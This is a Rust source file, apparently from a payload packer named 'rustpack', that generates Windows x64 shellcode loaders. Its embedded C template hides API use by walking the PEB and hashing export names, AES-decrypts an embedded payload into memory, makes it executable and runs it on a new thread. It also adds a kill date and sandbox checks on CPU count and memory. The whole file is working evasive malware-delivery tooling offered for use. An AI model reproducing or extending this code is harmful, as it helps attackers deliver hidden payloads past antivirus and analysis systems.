//! Native x64 position-independent output.
//!
//! The normal Rust loader is a PE and depends on the Windows loader for its
//! imports, relocations, TLS, and Rust runtime initialization. PIC output uses
//! a separate freestanding C backend instead. It resolves APIs by walking the
//! PEB, decrypts the embedded payload into newly allocated memory, and starts
//! it on a dedicated thread so callback-based consumers can return safely.
//! The linked PE is only an intermediate used to resolve internal RIP-relative
//! references; the returned artifact is its flat `.text` section prefixed with
//! a jump to the linked entry point.

use std::path::{Path, PathBuf};
use std::process::Command;

pub struct PicBuildConfig<'a> {
    pub ciphertext: &'a [u8],
    pub key: &'a [u8; 32],
    pub iv: &'a [u8; 16],
    pub payload_len: usize,
    pub kill_date_unix: u64,
    pub threshold_checks: bool,
}

pub struct PicBuildResult {
    pub source: String,
    pub temp_dir: PathBuf,
}

pub fn build(config: &PicBuildConfig<'_>, output_path: &Path) -> anyhow::Result<PicBuildResult> {
    if config.ciphertext.is_empty() || config.ciphertext.len() % 16 != 0 {
        anyhow::bail!("PIC ciphertext must be a non-empty AES block sequence");
    }

    let temp_dir = std::env::temp_dir().join(format!("rustpack_pic_{}", rand::random::<u32>()));
    std::fs::create_dir_all(&temp_dir)?;
    let source = render_source(config);
    let source_path = temp_dir.join("loader_pic.c");
    let pe_path = temp_dir.join("loader_pic.exe");
    std::fs::write(&source_path, &source)?;

    let compiler =
        std::env::var("RUSTPACK_MINGW_CC").unwrap_or_else(|_| "x86_64-w64-mingw32-gcc".to_string());
    let output = Command::new(&compiler)
        .args([
            "-Os",
            "-nostdlib",
            "-ffreestanding",
            "-fno-builtin",
            "-fno-stack-protector",
            "-fno-asynchronous-unwind-tables",
            "-fno-unwind-tables",
            "-fno-ident",
            "-fno-jump-tables",
            "-Wl,--entry,pic_entry",
            "-Wl,--subsystem,console",
            "-Wl,--disable-reloc-section",
            "-Wl,--gc-sections",
            "-o",
        ])
        .arg(&pe_path)
        .arg(&source_path)
        .output()
        .map_err(|e| anyhow::anyhow!("failed to run PIC compiler {compiler}: {e}"))?;
    if !output.status.success() {
        anyhow::bail!(
            "PIC compiler failed:\n{}",
            String::from_utf8_lossy(&output.stderr)
        );
    }

    let pe = std::fs::read(&pe_path)?;
    let shellcode = extract_flat_pic(&pe)?;
    if shellcode.starts_with(b"MZ") {
        anyhow::bail!("internal error: PIC output still contains a PE header");
    }
    if let Some(parent) = output_path.parent() {
        if !parent.as_os_str().is_empty() {
            std::fs::create_dir_all(parent)?;
        }
    }
    std::fs::write(output_path, &shellcode)?;

    Ok(PicBuildResult { source, temp_dir })
}

pub fn render_source(config: &PicBuildConfig<'_>) -> String {
    let (sbox, inv_sbox) = aes_sboxes();
    let mut source = PIC_TEMPLATE.to_string();
    for (name, value) in [
        ("__CIPHERTEXT__", format_c_bytes(config.ciphertext)),
        ("__KEY__", format_c_bytes(config.key)),
        ("__IV__", format_c_bytes(config.iv)),
        ("__SBOX__", format_c_bytes(&sbox)),
        ("__INV_SBOX__", format_c_bytes(&inv_sbox)),
        ("__CIPHERTEXT_LEN__", config.ciphertext.len().to_string()),
        ("__PAYLOAD_LEN__", config.payload_len.to_string()),
        ("__KILL_DATE__", config.kill_date_unix.to_string()),
        (
            "__THRESHOLD_CHECKS__",
            if config.threshold_checks { "1" } else { "0" }.to_string(),
        ),
        (
            "__HASH_VIRTUAL_ALLOC__",
            format!("0x{:08x}u", fnv1a(b"VirtualAlloc")),
        ),
        (
            "__HASH_VIRTUAL_PROTECT__",
            format!("0x{:08x}u", fnv1a(b"VirtualProtect")),
        ),
        (
            "__HASH_FLUSH_INSTRUCTION_CACHE__",
            format!("0x{:08x}u", fnv1a(b"FlushInstructionCache")),
        ),
        (
            "__HASH_CREATE_THREAD__",
            format!("0x{:08x}u", fnv1a(b"CreateThread")),
        ),
        (
            "__HASH_GET_SYSTEM_INFO__",
            format!("0x{:08x}u", fnv1a(b"GetSystemInfo")),
        ),
        (
            "__HASH_GLOBAL_MEMORY_STATUS_EX__",
            format!("0x{:08x}u", fnv1a(b"GlobalMemoryStatusEx")),
        ),
        (
            "__HASH_GET_SYSTEM_TIME_AS_FILE_TIME__",
            format!("0x{:08x}u", fnv1a(b"GetSystemTimeAsFileTime")),
        ),
    ] {
        source = source.replace(name, &value);
    }
    source
}

fn format_c_bytes(bytes: &[u8]) -> String {
    bytes
        .iter()
        .map(|byte| format!("0x{byte:02x}"))
        .collect::<Vec<_>>()
        .join(",")
}

fn fnv1a(bytes: &[u8]) -> u32 {
    let mut hash = 0x811c9dc5u32;
    for byte in bytes {
        hash ^= *byte as u32;
        hash = hash.wrapping_mul(0x01000193);
    }
    hash
}

fn gf_mul(mut a: u8, mut b: u8) -> u8 {
    let mut result = 0u8;
    while b != 0 {
        if b & 1 != 0 {
            result ^= a;
        }
        let high = a & 0x80;
        a <<= 1;
        if high != 0 {
            a ^= 0x1b;
        }
        b >>= 1;
    }
    result
}

fn gf_inverse(value: u8) -> u8 {
    if value == 0 {
        return 0;
    }
    let mut result = 1u8;
    let mut base = value;
    let mut exponent = 254u16;
    while exponent != 0 {
        if exponent & 1 != 0 {
            result = gf_mul(result, base);
        }
        base = gf_mul(base, base);
        exponent >>= 1;
    }
    result
}

fn aes_sboxes() -> ([u8; 256], [u8; 256]) {
    let mut sbox = [0u8; 256];
    let mut inverse = [0u8; 256];
    for value in 0..=255u16 {
        let inv = gf_inverse(value as u8);
        let substituted = inv
            ^ inv.rotate_left(1)
            ^ inv.rotate_left(2)
            ^ inv.rotate_left(3)
            ^ inv.rotate_left(4)
            ^ 0x63;
        sbox[value as usize] = substituted;
        inverse[substituted as usize] = value as u8;
    }
    (sbox, inverse)
}

fn read_u16(data: &[u8], offset: usize) -> anyhow::Result<u16> {
    let bytes: [u8; 2] = data
        .get(offset..offset + 2)
        .ok_or_else(|| anyhow::anyhow!("truncated PE at offset {offset:#x}"))?
        .try_into()?;
    Ok(u16::from_le_bytes(bytes))
}

fn read_u32(data: &[u8], offset: usize) -> anyhow::Result<u32> {
    let bytes: [u8; 4] = data
        .get(offset..offset + 4)
        .ok_or_else(|| anyhow::anyhow!("truncated PE at offset {offset:#x}"))?
        .try_into()?;
    Ok(u32::from_le_bytes(bytes))
}

/// Extract a linked, import-free `.text` section and prepend a relative jump
/// to its PE entry point. Internal RIP-relative references remain valid because
/// every byte in the section moves by the same five-byte prefix.
pub fn extract_flat_pic(pe: &[u8]) -> anyhow::Result<Vec<u8>> {
    if pe.get(0..2) != Some(b"MZ") {
        anyhow::bail!("PIC intermediate is not a PE file");
    }
    let pe_offset = read_u32(pe, 0x3c)? as usize;
    if pe.get(pe_offset..pe_offset + 4) != Some(b"PE\0\0") {
        anyhow::bail!("invalid PE signature");
    }
    let file_header = pe_offset + 4;
    let section_count = read_u16(pe, file_header + 2)? as usize;
    let optional_size = read_u16(pe, file_header + 16)? as usize;
    let optional = file_header + 20;
    if read_u16(pe, optional)? != 0x20b {
        anyhow::bail!("PIC backend only supports PE32+ x64 intermediates");
    }
    let entry_rva = read_u32(pe, optional + 16)?;
    let import_rva = read_u32(pe, optional + 112 + 8)?;
    let import_address_table_rva = read_u32(pe, optional + 112 + 12 * 8)?;
    let reloc_rva = read_u32(pe, optional + 112 + 5 * 8)?;
    // GNU ld emits a zero-filled .idata terminator even for a fully
    // freestanding image. A real imported symbol also creates an IAT.
    if import_rva != 0 && import_address_table_rva != 0 {
        anyhow::bail!("PIC intermediate unexpectedly contains an import table");
    }
    if reloc_rva != 0 {
        anyhow::bail!("PIC intermediate unexpectedly contains base relocations");
    }

    let sections = optional + optional_size;
    for index in 0..section_count {
        let section = sections + index * 40;
        let name = pe
            .get(section..section + 8)
            .ok_or_else(|| anyhow::anyhow!("truncated PE section table"))?;
        if !name.starts_with(b".text") {
            continue;
        }
        let virtual_size = read_u32(pe, section + 8)? as usize;
        let virtual_address = read_u32(pe, section + 12)?;
        let raw_size = read_u32(pe, section + 16)? as usize;
        let raw_offset = read_u32(pe, section + 20)? as usize;
        let meaningful_size = virtual_size.min(raw_size);
        let text = pe
            .get(raw_offset..raw_offset + meaningful_size)
            .ok_or_else(|| anyhow::anyhow!("truncated PE .text section"))?;
        if entry_rva < virtual_address {
            anyhow::bail!("PIC entry point precedes .text");
        }
        let entry_offset = (entry_rva - virtual_address) as usize;
        if entry_offset >= text.len() || entry_offset > i32::MAX as usize {
            anyhow::bail!("PIC entry point is outside .text");
        }
        let mut shellcode = Vec::with_capacity(5 + text.len());
        shellcode.push(0xe9);
        shellcode.extend_from_slice(&(entry_offset as i32).to_le_bytes());
        shellcode.extend_from_slice(text);
        return Ok(shellcode);
    }
    anyhow::bail!("PIC intermediate has no .text section")
}

const PIC_TEMPLATE: &str = r#"
typedef unsigned char u8;
typedef unsigned short u16;
typedef unsigned int u32;
typedef unsigned long long u64;
typedef unsigned long long usize;

#define PIC_ENTRY __attribute__((section(".text$A"), used))
#define PIC_DATA __attribute__((section(".text$Z"), used, aligned(16)))
#define MEM_COMMIT 0x1000u
#define MEM_RESERVE 0x2000u
#define PAGE_READWRITE 0x04u
#define PAGE_EXECUTE_READ 0x20u

typedef void *(*virtual_alloc_fn)(void *, usize, u32, u32);
typedef int (*virtual_protect_fn)(void *, usize, u32, u32 *);
typedef int (*flush_instruction_cache_fn)(void *, const void *, usize);
typedef void *(*create_thread_fn)(void *, usize, void *, void *, u32, u32 *);
typedef void (*get_system_info_fn)(void *);
typedef int (*global_memory_status_ex_fn)(void *);
typedef void (*get_system_time_as_file_time_fn)(void *);

typedef struct system_info {
    u16 processor_architecture;
    u16 reserved;
    u32 page_size;
    void *minimum_application_address;
    void *maximum_application_address;
    usize active_processor_mask;
    u32 number_of_processors;
    u32 processor_type;
    u32 allocation_granularity;
    u16 processor_level;
    u16 processor_revision;
} system_info;

typedef struct memory_status_ex {
    u32 length;
    u32 memory_load;
    u64 total_physical;
    u64 available_physical;
    u64 total_page_file;
    u64 available_page_file;
    u64 total_virtual;
    u64 available_virtual;
    u64 available_extended_virtual;
} memory_status_ex;

typedef struct file_time { u32 low; u32 high; } file_time;

static PIC_DATA const u8 packed_payload[__CIPHERTEXT_LEN__] = {__CIPHERTEXT__};
static PIC_DATA const u8 packed_key[32] = {__KEY__};
static PIC_DATA const u8 packed_iv[16] = {__IV__};
static PIC_DATA const u8 aes_sbox[256] = {__SBOX__};
static PIC_DATA const u8 aes_inv_sbox[256] = {__INV_SBOX__};

static u32 hash_ascii(const char *value) {
    u32 hash = 0x811c9dc5u;
    while (*value) {
        hash ^= (u8)*value++;
        hash *= 0x01000193u;
    }
    return hash;
}

static void *resolve_export(u8 *base, u32 wanted_hash) {
    u32 pe_offset = *(u32 *)(base + 0x3c);
    u8 *nt = base + pe_offset;
    u32 export_rva = *(u32 *)(nt + 0x88);
    u32 export_size = *(u32 *)(nt + 0x8c);
    u8 *directory;
    u32 count;
    u32 *names;
    u16 *ordinals;
    u32 *functions;
    u32 index;
    if (!export_rva) return (void *)0;
    directory = base + export_rva;
    count = *(u32 *)(directory + 0x18);
    functions = (u32 *)(base + *(u32 *)(directory + 0x1c));
    names = (u32 *)(base + *(u32 *)(directory + 0x20));
    ordinals = (u16 *)(base + *(u32 *)(directory + 0x24));
    for (index = 0; index < count; index++) {
        if (hash_ascii((const char *)(base + names[index])) == wanted_hash) {
            u32 rva = functions[ordinals[index]];
            if (rva >= export_rva && rva < export_rva + export_size) return (void *)0;
            return base + rva;
        }
    }
    return (void *)0;
}

static void *resolve_api(u32 wanted_hash) {
    u8 *peb;
    u8 *ldr;
    void **head;
    void **link;
    __asm__ volatile("movq %%gs:0x60, %0" : "=r"(peb));
    ldr = *(u8 **)(peb + 0x18);
    head = (void **)(ldr + 0x20);
    link = (void **)*head;
    while (link && link != head) {
        u8 *entry = (u8 *)link - 0x10;
        u8 *base = *(u8 **)(entry + 0x30);
        void *address = resolve_export(base, wanted_hash);
        if (address) return address;
        link = (void **)*link;
    }
    return (void *)0;
}

static u8 xtime(u8 value) {
    return (u8)((value << 1) ^ ((value & 0x80u) ? 0x1bu : 0u));
}

static u8 gf_multiply(u8 left, u8 right) {
    u8 result = 0;
    while (right) {
        if (right & 1u) result ^= left;
        left = xtime(left);
        right >>= 1;
    }
    return result;
}

static void expand_key(const u8 *key, u8 *round_key) {
    u32 generated = 0;
    u8 rcon = 1;
    u8 temp[4];
    u32 index;
    for (index = 0; index < 32; index++) round_key[index] = key[index];
    generated = 32;
    while (generated < 240) {
        for (index = 0; index < 4; index++) temp[index] = round_key[generated - 4 + index];
        if ((generated & 31u) == 0) {
            u8 first = temp[0];
            temp[0] = aes_sbox[temp[1]];
            temp[1] = aes_sbox[temp[2]];
            temp[2] = aes_sbox[temp[3]];
            temp[3] = aes_sbox[first];
            temp[0] ^= rcon;
            rcon = xtime(rcon);
        } else if ((generated & 31u) == 16) {
            for (index = 0; index < 4; index++) temp[index] = aes_sbox[temp[index]];
        }
        for (index = 0; index < 4 && generated < 240; index++, generated++) {
            round_key[generated] = round_key[generated - 32] ^ temp[index];
        }
    }
}

static void add_round_key(u8 state[16], const u8 *round_key, u32 round) {
    u32 index;
    for (index = 0; index < 16; index++) state[index] ^= round_key[round * 16 + index];
}

static void inverse_shift_rows(u8 state[16]) {
    u8 value;
    value = state[13]; state[13] = state[9]; state[9] = state[5]; state[5] = state[1]; state[1] = value;
    value = state[2]; state[2] = state[10]; state[10] = value;
    value = state[6]; state[6] = state[14]; state[14] = value;
    value = state[3]; state[3] = state[7]; state[7] = state[11]; state[11] = state[15]; state[15] = value;
}

static void inverse_sub_bytes(u8 state[16]) {
    u32 index;
    for (index = 0; index < 16; index++) state[index] = aes_inv_sbox[state[index]];
}

static void inverse_mix_columns(u8 state[16]) {
    u32 column;
    for (column = 0; column < 4; column++) {
        u32 offset = column * 4;
        u8 a = state[offset], b = state[offset + 1], c = state[offset + 2], d = state[offset + 3];
        state[offset] = gf_multiply(a, 14) ^ gf_multiply(b, 11) ^ gf_multiply(c, 13) ^ gf_multiply(d, 9);
        state[offset + 1] = gf_multiply(a, 9) ^ gf_multiply(b, 14) ^ gf_multiply(c, 11) ^ gf_multiply(d, 13);
        state[offset + 2] = gf_multiply(a, 13) ^ gf_multiply(b, 9) ^ gf_multiply(c, 14) ^ gf_multiply(d, 11);
        state[offset + 3] = gf_multiply(a, 11) ^ gf_multiply(b, 13) ^ gf_multiply(c, 9) ^ gf_multiply(d, 14);
    }
}

static void decrypt_block(u8 block[16], const u8 round_key[240]) {
    int round;
    add_round_key(block, round_key, 14);
    for (round = 13; round > 0; round--) {
        inverse_shift_rows(block);
        inverse_sub_bytes(block);
        add_round_key(block, round_key, (u32)round);
        inverse_mix_columns(block);
    }
    inverse_shift_rows(block);
    inverse_sub_bytes(block);
    add_round_key(block, round_key, 0);
}

static void decrypt_cbc(u8 *buffer, usize length) {
    u8 round_key[240];
    u8 previous[16];
    u8 current[16];
    usize offset;
    u32 index;
    expand_key(packed_key, round_key);
    for (index = 0; index < 16; index++) previous[index] = packed_iv[index];
    for (offset = 0; offset < length; offset += 16) {
        for (index = 0; index < 16; index++) current[index] = buffer[offset + index];
        decrypt_block(buffer + offset, round_key);
        for (index = 0; index < 16; index++) buffer[offset + index] ^= previous[index];
        for (index = 0; index < 16; index++) previous[index] = current[index];
    }
}

/* Some raw shellcode entry points expect ordinary call-frame semantics rather
   than being used directly as a Windows LPTHREAD_START_ROUTINE. */
static u32 run_payload(void *payload) {
    ((void (*)(void))payload)();
    return 0;
}

PIC_ENTRY void pic_entry(void) {
    virtual_alloc_fn virtual_alloc = (virtual_alloc_fn)resolve_api(__HASH_VIRTUAL_ALLOC__);
    virtual_protect_fn virtual_protect = (virtual_protect_fn)resolve_api(__HASH_VIRTUAL_PROTECT__);
    flush_instruction_cache_fn flush_instruction_cache = (flush_instruction_cache_fn)resolve_api(__HASH_FLUSH_INSTRUCTION_CACHE__);
    create_thread_fn create_thread = (create_thread_fn)resolve_api(__HASH_CREATE_THREAD__);
    get_system_time_as_file_time_fn get_time = (get_system_time_as_file_time_fn)resolve_api(__HASH_GET_SYSTEM_TIME_AS_FILE_TIME__);
    u8 *decoded;
    u32 index;
    u32 old_protection = 0;
    if (!virtual_alloc || !virtual_protect || !create_thread || !get_time) return;

    {
        file_time now;
        u64 ticks;
        u64 unix_time;
        get_time(&now);
        ticks = ((u64)now.high << 32) | now.low;
        unix_time = ticks / 10000000ull - 11644473600ull;
        if (unix_time > __KILL_DATE__ull) return;
    }

    if (__THRESHOLD_CHECKS__) {
        get_system_info_fn get_system_info = (get_system_info_fn)resolve_api(__HASH_GET_SYSTEM_INFO__);
        global_memory_status_ex_fn memory_status = (global_memory_status_ex_fn)resolve_api(__HASH_GLOBAL_MEMORY_STATUS_EX__);
        system_info system;
        memory_status_ex memory;
        u8 *system_bytes = (u8 *)&system;
        u8 *memory_bytes = (u8 *)&memory;
        if (!get_system_info || !memory_status) return;
        for (index = 0; index < sizeof(system); index++) system_bytes[index] = 0;
        for (index = 0; index < sizeof(memory); index++) memory_bytes[index] = 0;
        memory.length = sizeof(memory);
        get_system_info(&system);
        if (system.number_of_processors < 2) return;
        if (!memory_status(&memory) || memory.total_physical < 2147483648ull) return;
    }

    decoded = (u8 *)virtual_alloc((void *)0, __CIPHERTEXT_LEN__, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!decoded) return;
    for (index = 0; index < __CIPHERTEXT_LEN__; index++) decoded[index] = packed_payload[index];
    decrypt_cbc(decoded, __CIPHERTEXT_LEN__);
    if (!virtual_protect(decoded, __PAYLOAD_LEN__, PAGE_EXECUTE_READ, &old_protection)) return;
    if (flush_instruction_cache) flush_instruction_cache((void *)-1, decoded, __PAYLOAD_LEN__);
    /* The PIC may itself be invoked as a thread-pool callback or temporary
       export hook. Do not pin that caller inside a long-lived agent. */
    (void)create_thread((void *)0, 0, (void *)run_payload, decoded, 0, (u32 *)0);
}
"#;

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn generated_sboxes_match_fips_examples() {
        let (sbox, inverse) = aes_sboxes();
        assert_eq!(sbox[0x00], 0x63);
        assert_eq!(sbox[0x53], 0xed);
        assert_eq!(inverse[0x63], 0x00);
        assert_eq!(inverse[0xed], 0x53);
    }

    #[test]
    fn source_has_no_imported_api_calls() {
        let config = PicBuildConfig {
            ciphertext: &[0u8; 16],
            key: &[0u8; 32],
            iv: &[0u8; 16],
            payload_len: 1,
            kill_date_unix: 2_000_000_000,
            threshold_checks: true,
        };
        let source = render_source(&config);
        assert!(source.contains("resolve_api"));
        assert!(source.contains("static u32 run_payload"));
        assert!(source.contains("(void *)run_payload, decoded"));
        assert!(source.contains("PIC_ENTRY void pic_entry"));
        assert!(!source.contains("__CIPHERTEXT__"));
        assert!(!source.contains("__HASH_VIRTUAL_ALLOC__"));
    }
}
